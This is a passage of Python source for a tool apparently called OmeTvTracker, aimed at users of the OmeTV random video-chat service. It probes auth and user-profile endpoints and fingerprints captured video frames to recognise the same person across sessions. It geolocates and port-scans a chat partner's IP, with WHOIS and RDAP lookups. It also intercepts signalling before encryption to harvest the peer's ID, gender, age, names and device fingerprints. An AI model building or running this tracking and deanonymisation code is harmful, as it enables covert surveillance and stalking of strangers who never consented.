    for host in AUTH_HOSTS:
        page = _http_probe(host)
        text = (page.get("snippet") or "")
        if page.get("status") == 200:
            # le snippet ne suffit pas : on relit la page entiere
            try:
                req = urllib.request.Request(host, headers={"User-Agent": UA})
                with urllib.request.urlopen(req, timeout=8) as resp:
                    text = resp.read(300_000).decode("utf-8", "replace")
            except Exception:
                pass
        blob = text.lower()
        found = []
        for name, needles in AUTH_MARKERS.items():
            hits = sum(blob.count(n) for n in needles)
            if hits:
                found.append({"provider": name, "hits": hits})
                report["providers"][name] = report["providers"].get(name, 0) + hits
        report["pages"][host] = {"status": page.get("status"),
                                 "len": len(text), "providers": found}

    for host in ("https://ome.tv", "https://point-of-entry.com"):
        for path in AUTH_PATHS:
            url = host + path
            entry = {"url": url, "method": "GET"}
            entry.update(_http_probe(url))
            if entry.get("snippet"):
                entry["snippet"] = entry["snippet"][:200]
            report["endpoints"].append(entry)
        if userid:
            for tmpl in ("/api/users/%s", "/api/user/%s", "/api/profile/%s",
                         "/api/v1/users/%s", "/api/v1/user/%s"):
                url = host + (tmpl % urllib.parse.quote(str(userid)))
                entry = {"url": url, "method": "GET", "kind": "profil"}
                entry.update(_http_probe(url))
                if entry.get("snippet"):
                    entry["snippet"] = entry["snippet"][:200]
                report["endpoints"].append(entry)

    answering = [e for e in report["endpoints"]
                 if isinstance(e.get("status"), int) and e["status"] < 400]
    report["answering"] = len(answering)
    report["conclusion"] = (
        "providers vus dans le client : %s — routes qui repondent : %d/%d"
        % (", ".join(sorted(report["providers"])) or "aucun",
           len(answering), len(report["endpoints"])))
    path = os.path.join(DIRS["reports"], "auth_%s.json" % stamp())
    atomic_json(path, report)
    report["path"] = path
    return report


# --------------------------------------------------------------------------- #
#  Forensique image — decodeur PNG pur stdlib + empreinte perceptuelle
# --------------------------------------------------------------------------- #

PNG_SIG = b"\x89PNG\r\n\x1a\n"


def png_decode(blob):
    """Decode un PNG 8 bits non entrelace. Retourne (w, h, pixels RGB bytes).

    Leve ValueError sur tout ce qui n'est pas plage ou format gere : mieux vaut
    un refus net qu'une image a moitie remplie d'octets mal interpretes."""
    if not blob.startswith(PNG_SIG):
        raise ValueError("pas un PNG")
    pos = len(PNG_SIG)
    width = height = depth = ctype = None
    palette = None
    idat = []
    while pos + 8 <= len(blob):
        if pos + 8 > len(blob):
            break
        length = struct.unpack(">I", blob[pos:pos + 4])[0]
        ctag = blob[pos + 4:pos + 8]
        pos += 8
        if length > len(blob) - pos:
            raise ValueError("chunk tronque")
        data = blob[pos:pos + length]
        pos += length + 4
        if ctag == b"IHDR":
            width, height, depth, ctype, comp, filt, inter = struct.unpack(">IIBBBBB", data)
            if depth != 8 or inter != 0:
                raise ValueError("profondeur/entrelacement non gere")
            if ctype not in (0, 2, 3, 6):
                raise ValueError("type couleur %d non gere" % ctype)
        elif ctag == b"PLTE":
            palette = data
        elif ctag == b"IDAT":
            idat.append(data)
        elif ctag == b"IEND":
            break
    if width is None or not idat:
        raise ValueError("IHDR/IDAT manquant")
    channels = {0: 1, 2: 3, 3: 1, 6: 4}[ctype]
    raw = zlib.decompress(b"".join(idat))
    stride = width * channels
    expected = (stride + 1) * height
    if len(raw) < expected:
        raise ValueError("donnees tronquees")
    out = bytearray(stride * height)
    prev = bytearray(stride)
    src = 0
    for y in range(height):
        ftype = raw[src]
        src += 1
        line = bytearray(raw[src:src + stride])
        src += stride
        if ftype == 1:
            for i in range(channels, stride):
                line[i] = (line[i] + line[i - channels]) & 0xFF
        elif ftype == 2:
            for i in range(stride):
                line[i] = (line[i] + prev[i]) & 0xFF
        elif ftype == 3:
            for i in range(stride):
                left = line[i - channels] if i >= channels else 0
                line[i] = (line[i] + ((left + prev[i]) >> 1)) & 0xFF
        elif ftype == 4:
            for i in range(stride):
                a = line[i - channels] if i >= channels else 0
                b = prev[i]
                c = prev[i - channels] if i >= channels else 0
                p = a + b - c
                pa, pb, pc = abs(p - a), abs(p - b), abs(p - c)
                pred = a if (pa <= pb and pa <= pc) else (b if pb <= pc else c)
                line[i] = (line[i] + pred) & 0xFF
        elif ftype != 0:
            raise ValueError("filtre %d inconnu" % ftype)
        out[y * stride:(y + 1) * stride] = line
        prev = line

    if ctype == 2:
        return width, height, bytes(out)
    rgb = bytearray(width * height * 3)
    if ctype == 6:
        for i in range(width * height):
            rgb[i * 3:i * 3 + 3] = out[i * 4:i * 4 + 3]
    elif ctype == 0:
        for i in range(width * height):
            v = out[i]
            rgb[i * 3] = rgb[i * 3 + 1] = rgb[i * 3 + 2] = v
    else:
        if not palette:
            raise ValueError("palette absente")
        for i in range(width * height):
            idx = out[i] * 3
            if idx + 2 >= len(palette):
                raise ValueError("index palette hors plage")
            rgb[i * 3:i * 3 + 3] = palette[idx:idx + 3]
    return width, height, bytes(rgb)


def _resize_gray(width, height, rgb, tw, th):
    """Sous-echantillonnage par moyenne de blocs en niveaux de gris.

    Accumulation en entiers non bornes puis division : clamper a 255 a chaque
    pixel ecraserait toute l'echelle et rendrait l'empreinte constante."""
    acc = [0] * (tw * th)
    counts = [0] * (tw * th)
    for y in range(height):
        row = (y * th // height) * tw
        base = y * width * 3
        for x in range(width):
            p = base + x * 3
            cell = row + x * tw // width
            acc[cell] += (rgb[p] * 299 + rgb[p + 1] * 587 + rgb[p + 2] * 114) // 1000
            counts[cell] += 1
    for i in range(tw * th):
        if counts[i]:
            acc[i] //= counts[i]
    return acc


def image_signature(blob):
    """Empreinte perceptuelle + statistiques d'une frame capturee.

    dHash 64 bits : robuste au recompression et au bruit, sert a dedupliquer
    et a reconnaitre la meme personne entre deux sessions."""
    width, height, rgb = png_decode(blob)
    if width < 8 or height < 8:
        raise ValueError("image trop petite")

    # dHash 9x8 -> 64 bits
    gw, gh = 9, 8
    small = _resize_gray(width, height, rgb, gw, gh)
    bits = 0
    for y in range(gh):
        row = y * gw
        for x in range(gw - 1):
            bits = (bits << 1) | (1 if small[row + x] > small[row + x + 1] else 0)

    # aHash 8x8 -> seuil sur la moyenne
    awe = _resize_gray(width, height, rgb, 8, 8)
    avg = sum(awe) / len(awe)
    abits = 0
    for v in awe:
        abits = (abits << 1) | (1 if v > avg else 0)

    # statistiques globales sur un echantillon regulier
    step = max(1, (width * height) // 20000)
    lum_sum = lum_sq = 0
    samples = 0
    skin = 0
    hist = {}
    for idx in range(0, width * height, step):
        p = idx * 3
        r, g, b = rgb[p], rgb[p + 1], rgb[p + 2]
        lum = (r * 299 + g * 587 + b * 114) // 1000
        lum_sum += lum
        lum_sq += lum * lum
        samples += 1
        key = ((r >> 4) << 8) | ((g >> 4) << 4) | (b >> 4)
        hist[key] = hist.get(key, 0) + 1
        # regle YCbCr classique, tolerante a l'eclairage
        cb = 128 - 0.168736 * r - 0.331264 * g + 0.5 * b
        cr = 128 + 0.5 * r - 0.418688 * g - 0.081312 * b
        if 77 <= cb <= 127 and 133 <= cr <= 173 and lum > 40:
            skin += 1

    mean = lum_sum / samples if samples else 0
    var = max(0.0, lum_sq / samples - mean * mean) if samples else 0.0

    top = []
    for key, cnt in sorted(hist.items(), key=lambda kv: -kv[1])[:5]:
        top.append({"rgb": "#%02x%02x%02x" % (
            ((key >> 8) & 0xF) * 17, ((key >> 4) & 0xF) * 17, (key & 0xF) * 17),
            "pct": round(cnt * 100.0 / max(1, samples), 1)})

    # nettete : ecart moyen entre pixels voisins de la version 32x32
    edge = _resize_gray(width, height, rgb, 32, 32)
    diff = 0
    for y in range(32):
        for x in range(31):
            diff += abs(edge[y * 32 + x] - edge[y * 32 + x + 1])
    sharp = diff / (32 * 31)

    return {
        "width": width, "height": height,
        "dhash": "%016x" % (bits & 0xFFFFFFFFFFFFFFFF),
        "ahash": "%016x" % (abits & 0xFFFFFFFFFFFFFFFF),
        "brightness": round(mean, 1),
        "contrast": round(var ** 0.5, 1),
        "sharpness": round(sharp, 2),
        "skin_pct": round(skin * 100.0 / max(1, samples), 1),
        "palette": top,
        "aspect": round(width / float(height), 3) if height else None,
        "bytes": len(blob),
    }


def hamming(a, b):
    try:
        return bin(int(a, 16) ^ int(b, 16)).count("1")
    except (TypeError, ValueError):
        return 64


# --------------------------------------------------------------------------- #
#  Renseignement IP profond — RDAP, BGP, multi-source
# --------------------------------------------------------------------------- #

RDAP_BOOTSTRAP = "https://rdap.org/ip/%s"


def ip_rdap(ip):
    """Bloc reseau, structure et abuse depuis RDAP (registre officiel).

    rdap.org renvoie 406 sans l'en-tete Accept : on le pose explicitement."""
    try:
        request = urllib.request.Request(
            RDAP_BOOTSTRAP % ip,
            headers={"Accept": "application/rdap+json",
                     "User-Agent": "OmeTvTracker/%s" % VERSION})
        with urllib.request.urlopen(request, timeout=8) as response:
            data = json.loads(response.read().decode("utf-8", "replace"))
    except Exception as exc:
        return {"error": type(exc).__name__}
    out = {"handle": data.get("handle"), "name": data.get("name"),
           "type": data.get("type"), "country": data.get("country")}
    emails = []
    for ent in data.get("entities") or []:
        roles = ent.get("roles") or []
        vcard = ent.get("vcardArray") or []
        name = None
        if len(vcard) > 1:
            for field in vcard[1]:
                if not field:
                    continue
                if field[0] == "fn":
                    name = field[3]
                elif field[0] == "email" and field[3]:
                    address = str(field[3]).replace("mailto:", "").strip()
                    if "@" in address and address.lower() not in [e.lower() for e in emails]:
                        emails.append(address)
        if name and any(r in roles for r in ("registrant", "administrative", "abuse")):
            out.setdefault("entities", {})[",".join(roles) or "?"] = name
    if emails:
        out["emails"] = emails
    for event in data.get("events") or []:
        if event.get("eventAction") in ("registration", "last changed"):
            out.setdefault("events", {})[event["eventAction"]] = event.get("eventDate")
    out["range"] = data.get("startAddress") and "%s - %s" % (
        data.get("startAddress"), data.get("endAddress"))
    return out


def ip_bgp(ip):
    """Prefixe annonce et AS proprietaire via RIPEstat."""
    try:
        data = http_json("https://stat.ripe.net/data/prefix-overview/data.json?resource=%s&sourceapp=ometv" % ip,
                         timeout=8)
        payload = (data.get("data") or {})
        prefixes = payload.get("prefixes") or []
        out = {"prefix": payload.get("resource") or (prefixes[0] if prefixes else None),
               "asns": []}
        for asn in (payload.get("asns") or [])[:4]:
            out["asns"].append({"asn": asn.get("asn"), "holder": asn.get("holder")})
        return out
    except Exception as exc:
        return {"error": type(exc).__name__}


GEO_PROVIDERS = [
    ("ip-api", "http://ip-api.com/json/%s?fields=status,country,countryCode,regionName,"
               "city,zip,lat,lon,timezone,isp,org,as,mobile,proxy,hosting,query"),
    ("ipwho", "https://ipwho.is/%s"),
    ("ipapi", "https://ipapi.co/%s/json/"),
]


def ip_multi_geo(ip):
    """Croise plusieurs fournisseurs. Desaccord = ville incertaine, pas un bug."""
    seen, votes, raw = [], {}, {}
    for name, tmpl in GEO_PROVIDERS:
        try:
            data = http_json(tmpl % ip, timeout=7)
        except Exception:
            continue
        if not isinstance(data, dict) or data.get("success") is False or data.get("error"):
            continue
        if data.get("status") and data.get("status") != "success":
            continue
        city = data.get("city") or data.get("region")
        if city:
            votes[city] = votes.get(city, 0) + 1
        seen.append(name)
        raw[name] = {k: data.get(k) for k in
                     ("country", "countryCode", "country_code", "region", "regionName",
                      "city", "isp", "org", "as", "timezone", "connection")}
    consensus = None
    if votes:
        consensus = sorted(votes.items(), key=lambda kv: -kv[1])[0]
    return {"sources": seen, "city_votes": votes,
            "consensus_city": consensus[0] if consensus else None,
            "consensus_weight": consensus[1] if consensus else 0,
            "raw": raw}


def ip_intel(ip, deep=True):
    """Fiche complete d'une IP pair : geo, ASN, bloc, contacts, ports, pivots."""
    out = {"ip": ip, "ts": now_iso()}
    if not valid_ip(ip):
        return {"ip": ip, "error": "ip invalide"}
    if is_private_ip(ip):
        out["scope"] = "prive (LAN)"
        out["note"] = ("adresse locale : elle identifie une machine sur son reseau, "
                       "pas une personne. Rien a interroger a l'exterieur.")
        out["email"] = email_leads(ip, geo={})
        return out
    out["scope"] = "public"
    out["geo"] = GEO.cache.get(ip) or GEO.lookup(ip)
    out["local_time"] = local_time(out["geo"].get("timezone"), out["geo"].get("lon"))
    out["reverse_dns"] = reverse_dns(ip)
    out["rdap"] = ip_rdap(ip)
    out["bgp"] = ip_bgp(ip)
    out["whois"] = whois_ip(ip)
    asn = ((out["bgp"].get("asns") or [{}])[0] or {}).get("asn")
    out["asn_whois"] = whois_asn(asn) if asn else {}
    if not out["geo"].get("rdns") and out["reverse_dns"]:
        out["geo"]["rdns"] = out["reverse_dns"]
    # les emails du WHOIS ASN rejoignent la liste des contacts reseau
    if out["asn_whois"].get("abuse_mailbox"):
        out["whois"].setdefault("abuse_mailbox", out["asn_whois"]["abuse_mailbox"])
    out["email"] = email_leads(ip, out["geo"], out["rdap"], out["whois"], out["bgp"])
    if deep:
        out["multi_geo"] = ip_multi_geo(ip)
        out["ports"] = port_scan(ip)
    out["pivots"] = build_pivots(ip)
    return out


# --------------------------------------------------------------------------- #
#  WHOIS port 43 — contacts reels attaches a la connexion
# --------------------------------------------------------------------------- #

WHOIS_IANA = ("whois.iana.org", 43)
WHOIS_FIELDS = {
    "netname": "netname", "netname:": "netname",
    "netrange": "inetnum", "cidr": "inetnum", "inet6num": "inetnum",
    "org-name": "org", "orgname": "org", "org-name:": "org",
    "organization": "org", "owner": "org", "descr": "descr",
    "country": "country", "route": "route", "inetnum": "inetnum",
    "mnt-by": "maintainer", "abuse-mailbox": "abuse_mailbox",
    "orgabuseemail": "abuse_mailbox", "abuse-mailbox:": "abuse_mailbox",
    "e-mail": "email", "email": "email",
    "notify": "notify", "changed": "changed",
}


def whois_query(server, query, timeout=8, port=43):
    """Requete WHOIS brute sur le port 43. Retourne le texte, jamais d'exception."""
    try:
        with socket.create_connection((server, port), timeout=timeout) as sock:
            sock.settimeout(timeout)
            sock.sendall((query + "\r\n").encode("ascii", "ignore"))
            chunks = []
            total = 0
            while total < 250_000:
                data = sock.recv(8192)
                if not data:
                    break
                chunks.append(data)
                total += len(data)
    except (OSError, socket.timeout):
        return ""
    return b"".join(chunks).decode("utf-8", "replace")


def whois_parse(text):
    """Extrait les champs utiles. Les cles WHOIS varient par registre."""
    out = {}
    for raw in text.splitlines():
        if ":" not in raw:
            continue
        key, _, value = raw.partition(":")
        key = key.strip().lower()
        value = value.strip()
        if not value:
            continue
        target = WHOIS_FIELDS.get(key)
        if not target:
            continue
        if target in ("abuse_mailbox", "email", "notify"):
            emails = re.findall(r"[\w.+-]+@[\w-]+\.[\w.-]+", value)
            bucket = out.setdefault(target, [])
            for email in emails:
                if email.lower() not in [e.lower() for e in bucket]:
                    bucket.append(email)
            continue
        out.setdefault(target, value[:200])
    return out


def whois_ip(ip):
    """Bootstrap IANA puis registre de tutelle. Le refer: est la seule source fiable."""
    meta = whois_parse(whois_query(WHOIS_IANA[0], ip))
    server = None
    for line in whois_query("whois.iana.org", ip).splitlines():
        low = line.lower()
        if low.startswith("refer:") or low.startswith("whois:"):
            server = line.split(":", 1)[1].strip()
            break
    result = {"server": server, "iana": meta}
    if not server:
        return result
    text = whois_query(server, ip)
    result["raw_len"] = len(text)
    result.update(whois_parse(text))
    if "error" in text.lower() and not result.get("netname"):
        result["note"] = "reponse courte du registre"
    # chaine de references (RIPE -> LACNIC, etc.)
    for line in text.splitlines():
        low = line.lower()
        if low.startswith("refer:") or low.startswith("whois:"):
            next_server = line.split(":", 1)[1].strip()
            if next_server and next_server != server:
                deeper = whois_query(next_server, ip)
                if deeper:
                    result["referral"] = next_server
                    merged = whois_parse(deeper)
                    for key, val in merged.items():
                        result.setdefault(key, val)
            break
    return result


def whois_asn(asn):
    """Contact abuse de l'AS qui heberge l'IP."""
    number = re.sub(r"\D", "", str(asn or ""))
    if not number:
        return {}
    text = whois_query("whois.radb.net", "-i origin AS%s" % number, timeout=6)
    parsed = whois_parse(text)
    if not parsed.get("abuse_mailbox"):
        alt = whois_parse(whois_query("whois.ripe.net", "AS%s" % number, timeout=6))
        for key, val in alt.items():
            parsed.setdefault(key, val)
    parsed["asn"] = "AS" + number
    return parsed


DERIVED_LOCALPARTS = ("abuse", "noc", "postmaster", "security", "cert")


def email_leads(ip, geo=None, rdap=None, whois=None, bgp=None):
    """Tous les emails relies a la connexion, classes par nature.

    Aucun de ces emails n'appartient a la personne : ce sont ceux de son FAI ou
    du titulaire du bloc. C'est la seule couche email qui existe cote reseau —
    OmeTV ne transporte aucune adresse. Le reste de la chaine est derive du
    visage, pas de la connexion."""
    leads = []
    seen = set()

    def add(email, kind, source, confidence, note=None):
        key = email.lower().strip()
        if not key or "@" not in key or key in seen:
            return
        seen.add(key)
        entry = {"email": key, "kind": kind, "source": source,
                 "confidence": confidence}
        if note:
            entry["note"] = note
        leads.append(entry)

    rdap = rdap or {}
    whois = whois or {}
    geo = geo or {}
    bgp = bgp or {}

    for source, blob in (("rdap", rdap), ("whois", whois)):
        for email in (blob.get("entities", {}) or {}).values() if isinstance(blob.get("entities"), dict) else []:
            if isinstance(email, str) and "@" in email:
                add(email, "titulaire du bloc", source, "directe")
    for email in (rdap.get("emails") or []):
        add(email, "titulaire du bloc", "rdap", "directe")
    for email in (whois.get("abuse_mailbox") or []):
        add(email, "abuse du reseau", "whois", "directe")
    for email in (whois.get("email") or []):
        add(email, "contact technique", "whois", "directe")
    for email in (whois.get("notify") or []):
        add(email, "notification de changement", "whois", "directe")

    asn_info = (bgp.get("asns") or [{}])[0] if bgp.get("asns") else {}
    asn_holder = (asn_info.get("holder") or "").strip()

    # domaine deduit du PTR : static-42-1-2-3.isp.net -> isp.net
    ptr = (geo.get("rdns") or "") or (whois.get("netname") or "")
    domain = None
    match = re.search(r"([a-z0-9-]+(?:\.[a-z0-9-]+)*\.[a-z]{2,})$", ptr.lower())
    if match:
        parts = match.group(1).split(".")
        domain = ".".join(parts[-2:])
    if domain and not is_private_ip(ip):
        for local in DERIVED_LOCALPARTS:
            add("%s@%s" % (local, domain), "role deduit du PTR", "derivation", "faible",
                "boite de role, pas une personne")

    org = (whois.get("org") or geo.get("org") or geo.get("isp") or asn_holder or "").strip()
    return {"org": org, "asn": asn_info.get("asn"), "asn_holder": asn_holder,
            "domain": domain, "leads": leads,
            "note": ("aucune adresse personnelle ne transite par le protocole OmeTV ; "
                     "ces boites sont celles du reseau qui heberge la connexion")}


# --------------------------------------------------------------------------- #
#  Capture reseau — le canal de la page vers les serveurs OmeTV
# --------------------------------------------------------------------------- #

SIGNAL_PATTERNS = [
    ("stun", re.compile(r"stun|turn|:3478|:5349|relay", re.I)),
    ("signal", re.compile(r"/ws|websocket|signal|socket\.io|engine\.io|wss?://", re.I)),
    ("api", re.compile(r"/api/|/v\d/|/graphql|/rest/", re.I)),
    ("media", re.compile(r"\.(m3u8|mpd|webm|mp4|ogg|opus)(\?|$)", re.I)),
    ("asset", re.compile(r"\.(js|css|png|jpg|woff2?|svg|ico)(\?|$)", re.I)),
]

INTEREST_KEYS = ("id", "peer", "peerId", "partnerId", "sessionId", "session", "userId",
                 "uid", "country", "countryCode", "region", "city", "gender", "sex",
                 "age", "tag", "tags", "token", "auth", "key", "sdp", "candidate",
                 "turn", "stun", "ice", "offer", "answer", "match", "room")


def classify_url(url):
    for kind, pat in SIGNAL_PATTERNS:
        if pat.search(url or ""):
            return kind
    return "other"


class SignalLog:
    """Tout ce que la page dit a OmeTV et ce qu'OmeTV lui repond.

    Capture par CDP Network : handshakes WebSocket, frames texte/binaire,
    requetes API, reponses. C'est le chainon qui manquait — le SDP montre le
    media, ceci montre la signalisation et le matchmaking."""

    MAX_FRAMES = 3000
    MAX_PREVIEW = 1600

    def __init__(self):
        self.lock = threading.RLock()
        self.frames = []          # flux chronologique
        self.ws = {}              # url -> metadonnees
        self.hosts = {}           # host -> compteurs
        self.keys = {}            # cle de signalisation -> valeurs vues
        self.requests = 0
        self.bytes_in = 0
        self.bytes_out = 0

    def reset(self):
        with self.lock:
            self.frames.clear()
            self.ws.clear()
            self.hosts.clear()
            self.keys.clear()
            self.requests = self.bytes_in = self.bytes_out = 0

    def _host(self, url):
        try:
            return (urlsplit(url).hostname or "").lower()
        except Exception:
            return ""

    def _bump(self, url):
        host = self._host(url) or "(local)"
        entry = self.hosts.setdefault(host, {"count": 0, "kinds": {}, "status": {}})
        entry["count"] += 1
        return entry

    def _walk(self, obj, prefix=""):
        found = {}
        if isinstance(obj, dict):
            for key, val in obj.items():
                lk = str(key)
                if lk in INTEREST_KEYS and isinstance(val, (str, int, float, bool)):
                    text = str(val)
                    if 0 < len(text) <= 120:
                        found.setdefault(prefix + lk, set()).add(text)
                if isinstance(val, (dict, list)):
                    found.update({k: v for k, v in self._walk(val, prefix + lk + ".").items()})
        elif isinstance(obj, list):
            for item in obj[:20]:
                if isinstance(item, (dict, list)):
                    found.update(self._walk(item, prefix))
        return found

    def _remember(self, payload):
        """Extrait les champs de signalisation d'une frame et les agrege."""
        stripped = payload.strip()
        if not stripped or stripped[0] not in "{[":
            return None
        try:
            data = json.loads(stripped)
        except ValueError:
            return None
        found = self._walk(data)
        if not found:
            return None
        summary = {}
        with self.lock:
            for key, values in found.items():
                bucket = self.keys.setdefault(key, [])
                for value in values:
                    if value not in bucket:
                        if len(bucket) < 40:
                            bucket.append(value)
                summary[key] = sorted(values)[:6]
        return summary

    def add_ws_open(self, url, initiator=None):
        if not url:
            return
        with self.lock:
            entry = self.ws.setdefault(url, {"frames": 0, "bytes": 0, "opened": now_iso(),
                                             "initiator": initiator})
        self._bump(url)

    def add_ws_handshake(self, url, request=None, response=None):
        if not url:
            return
        with self.lock:
            entry = self.ws.setdefault(url, {"frames": 0, "bytes": 0})
            if request:
                entry["request"] = {
                    "status": request.get("statusCode") or request.get("status"),
                    "headers": dict(list((request.get("headers") or {}).items())[:20]),
                }
                if request.get("headers") and request["headers"].get("Cookie"):
                    entry["cookie"] = len(request["headers"]["Cookie"])
            if response:
                entry["response"] = {
                    "status": response.get("status"),
                    "protocol": (response.get("response") or {}).get("protocol"),
                    "headers": dict(list(((response.get("response") or {}).get("headers") or {}).items())[:20]),
                }
            entry["connected"] = True

    def add_frame(self, url, direction, opcode, payload, size=None):
        size = size if size is not None else len(payload or "")
        with self.lock:
            entry = self.ws.setdefault(url, {"frames": 0, "bytes": 0})
            entry["frames"] += 1
            entry["bytes"] += size
            if direction == "in":
                self.bytes_in += size
            else:
                self.bytes_out += size
        text = payload or ""
        extra = {}
        if opcode == 2 or (opcode is None and text and " " not in text[:80]
                           and re.match(r"^[A-Za-z0-9+/=]+$", text[:40] or "")):
            extra = self._decode_binary(text)
            text = extra.get("strings") or extra.get("hex") or text
        summary = self._remember(payload or "")
        record = {
            "ts": now_iso(), "dir": direction, "opcode": opcode,
            "size": size, "url": url or "ws:?", "host": self._host(url),
            "preview": text[:self.MAX_PREVIEW],
            "summary": summary,
        }
        record.update({k: v for k, v in extra.items() if k != "strings"})
        with self.lock:
            self.frames.append(record)
            if len(self.frames) > self.MAX_FRAMES:
                del self.frames[:len(self.frames) - self.MAX_FRAMES]

    @staticmethod
    def _decode_binary(payload):
        """Frame binaire CDP : base64. On rend hex + chaines lisibles + entropie.

        Une entropie proche de 8 bits/octet signifie chiffrement ou compression :
        le contenu n'est pas lisible sans la cle, et c'est une information en soi."""
        raw = None
        try:
            raw = base64.b64decode(payload + "=" * (-len(payload) % 4), validate=False)
        except Exception:
            return {}
        if not raw:
            return {}
        counts = [0] * 256
        for byte in raw:
            counts[byte] += 1
        total = float(len(raw))
        entropy = 0.0
        for c in counts:
            if c:
                p = c / total
                entropy -= p * math.log2(p)
        strings = re.findall(rb"[ -~]{4,}", raw)
        return {
            "hex": raw[:48].hex(),
            "strings": b" | ".join(strings[:12]).decode("latin-1", "replace")[:400],
            "entropy": round(entropy, 2),
            "binary": True,
        }

    def add_request(self, url, method, headers=None, post=None):
        host = self._bump(url)
        kind = classify_url(url)
        with self.lock:
            host["kinds"][kind] = host["kinds"].get(kind, 0) + 1
            self.requests += 1
        if post and kind in ("api", "signal"):
            self.add_frame(url, "out", "http", str(post)[:self.MAX_PREVIEW])

    def add_response(self, url, status, mime=None):
        host = self._bump(url)
        with self.lock:
            host["status"][str(status)] = host["status"].get(str(status), 0) + 1

    def snapshot(self):
        with self.lock:
            return {
                "frames": list(self.frames[-400:]),
                "ws": json.loads(json.dumps(self.ws)),
                "hosts": json.loads(json.dumps(self.hosts)),
                "keys": json.loads(json.dumps(self.keys)),
                "requests": self.requests,
                "bytes_in": self.bytes_in,
                "bytes_out": self.bytes_out,
                "total_frames": len(self.frames),
            }


SIGNALS = SignalLog()


# --------------------------------------------------------------------------- #
#  Signalisation en clair — l'etage applicatif, sous le chiffrement
# --------------------------------------------------------------------------- #

PLAIN_INTEREST = {
    "userid": "UserId", "id": "Id", "peerid": "PeerId", "sessionid": "SessionId",
    "room": "Room", "gender": "Gender", "age": "Age", "country": "Country",
    "region": "Region", "city": "City", "originid": "OriginId",
    "fingerprint": "Fingerprint", "fingerprint2": "Fingerprint2",
    "initaladdr": "InitalAddr", "initialaddr": "InitalAddr",
    "version": "Version", "versioncode": "VersionCode",
    "online": "Online", "error": "Error", "details": "Details",
    "provider": "Provider", "auth": "Auth", "authtype": "AuthType",
    "email": "Email", "mail": "Mail", "phone": "Phone", "name": "Name",
    "firstname": "FirstName", "lastname": "LastName", "nickname": "Nickname",
    "login": "Login", "social": "Social", "socialid": "SocialId",
    "facebook": "Facebook", "google": "Google", "vk": "Vk", "apple": "Apple",
    "token": "Token", "hmac": "Hmac", "firstlogin": "FirstLogin",
    "device": "Device", "deviceid": "DeviceId", "platform": "Platform",
    "ostype": "OS", "useragent": "userAgent", "interests": "Interests",
    "tags": "Tags", "banned": "Banned", "premium": "Premium",
}

PROVIDER_NAMES = ("facebook", "google", "apple", "vk", "ok", "instagram",
                  "twitter", "discord", "email", "mail", "phone", "sms",
                  "telegram", "snapchat", "tiktok")


class PlainLog:
    """Frames en clair, capturees avant chiffrement.

    L'app encode le JSON puis le chiffre (CryptoJS AES). En enveloppant
    TextEncoder/TextDecoder, on lit exactement ce que le client construit et ce
    que le serveur lui renvoie — sans toucher a la cle."""

    MAX = 600
    MAX_TEXT = 24_000

    def __init__(self):
        self.lock = threading.RLock()
        self.frames = []
        self.keys = {}
        self.own = {"UserId": None}
        self.peer = {}
        self.provider = {}
        self.seen = set()

    @staticmethod
    def _split(text):
        """Certaines frames portent une lettre de type avant le JSON."""
        stripped = text.strip()
        if len(stripped) > 1 and stripped[1] in "{[" and stripped[0].isalpha():
            return stripped[0], stripped[1:]
        return None, stripped

    def _walk(self, obj, prefix="", out=None, depth=0):
        out = out if out is not None else {}
        if depth > 4:
            return out
        if isinstance(obj, dict):
            for key, val in obj.items():
                lk = str(key)
                low = lk.lower()
                if isinstance(val, (str, int, float, bool)) or val is None:
                    text = "" if val is None else str(val)
                    if 0 < len(text) <= 300:
                        label = PLAIN_INTEREST.get(low)
                        if label:
                            out.setdefault(prefix + label, set()).add(text)
                        if low in ("provider", "auth", "authtype", "social", "login"):
                            for name in PROVIDER_NAMES:
                                if name in text.lower():
                                    out.setdefault("_provider", set()).add(name)
                elif isinstance(val, (dict, list)):
                    self._walk(val, prefix + lk + ".", out, depth + 1)
        elif isinstance(obj, list):
            for item in obj[:12]:
                if isinstance(item, (dict, list)):
                    self._walk(item, prefix, out, depth + 1)
        return out

    def add(self, direction, text):
        if not text or not isinstance(text, str):
            return {"ok": False, "reason": "vide"}
        text = text[:self.MAX_TEXT]
        key = (direction, len(text), text[:48], text[-24:])
        with self.lock:
            if key in self.seen:
                return {"ok": True, "dup": True}
            if len(self.seen) > 4000:
                self.seen.clear()
            self.seen.add(key)

        kind, body = self._split(text)
        data = None
        if body[:1] in ("{", "["):
            try:
                data = json.loads(body)
            except ValueError:
                data = None
        record = {"ts": now_iso(), "dir": direction, "kind": kind,
                  "len": len(text), "json": data is not None,
                  "preview": body[:600] if data is None else None}
        found = {}
        if isinstance(data, (dict, list)):
            found = self._walk(data)
            record["fields"] = {k: sorted(v)[:6] for k, v in found.items()
                                if not k.startswith("_")}

        with self.lock:
            login = (isinstance(data, dict) and
                     ("FirstLogin" in data or "Hmac" in data) and data.get("UserId"))
            if login and not self.own.get("UserId"):
                self.own = {"UserId": data.get("UserId"),
                            "CreatedAt": data.get("CreatedAt"),
                            "InitalAddr": data.get("InitalAddr"),
                            "OriginId": data.get("OriginId"),
                            "Gender": data.get("Gender"),
                            "Room": data.get("Room"),
                            "Version": data.get("Version")}
                record["role"] = "nous"
                extra = data.get("ExtraUserData") or {}
                if extra.get("userAgent"):
                    self.own["userAgent"] = extra["userAgent"]
            elif isinstance(data, dict) and data.get("UserId"):
                uid = data["UserId"]
                if uid != self.own.get("UserId"):
                    record["role"] = "pair"
                    self.peer["_at"] = now_iso()
                    for label in ("UserId", "Gender", "Country", "Age", "Room",
                                  "Nickname", "Name", "FirstName", "LastName",
                                  "Interests", "Tags", "Fingerprint", "Flag", "IsPremium"):
                        if data.get(label) is not None:
                            self.peer[label] = data.get(label)
            if "_provider" in found:
                for name in sorted(found["_provider"]):
                    self.provider[name] = self.provider.get(name, 0) + 1
            for key_name, values in found.items():
                if key_name.startswith("_"):
                    continue
                bucket = self.keys.setdefault(key_name, [])
                for value in values:
                    if value not in bucket and len(bucket) < 40:
                        bucket.append(value)
            self.frames.append(record)
            if len(self.frames) > self.MAX:
                del self.frames[:len(self.frames) - self.MAX]
        return {"ok": True, "json": data is not None, "role": record.get("role")}

    def snapshot(self):
        with self.lock:
            return {"frames": list(self.frames[-80:]), "keys": dict(self.keys),
                    "own": dict(self.own), "peer": dict(self.peer),
                    "provider": dict(self.provider),
                    "provider_name": (sorted(self.provider, key=lambda k: -self.provider[k])[0]
                                      if self.provider else None),
                    "count": len(self.frames)}

    def reset(self):
        with self.lock:
            self.frames, self.keys, self.peer, self.provider, self.seen = [], {}, {}, {}, set()
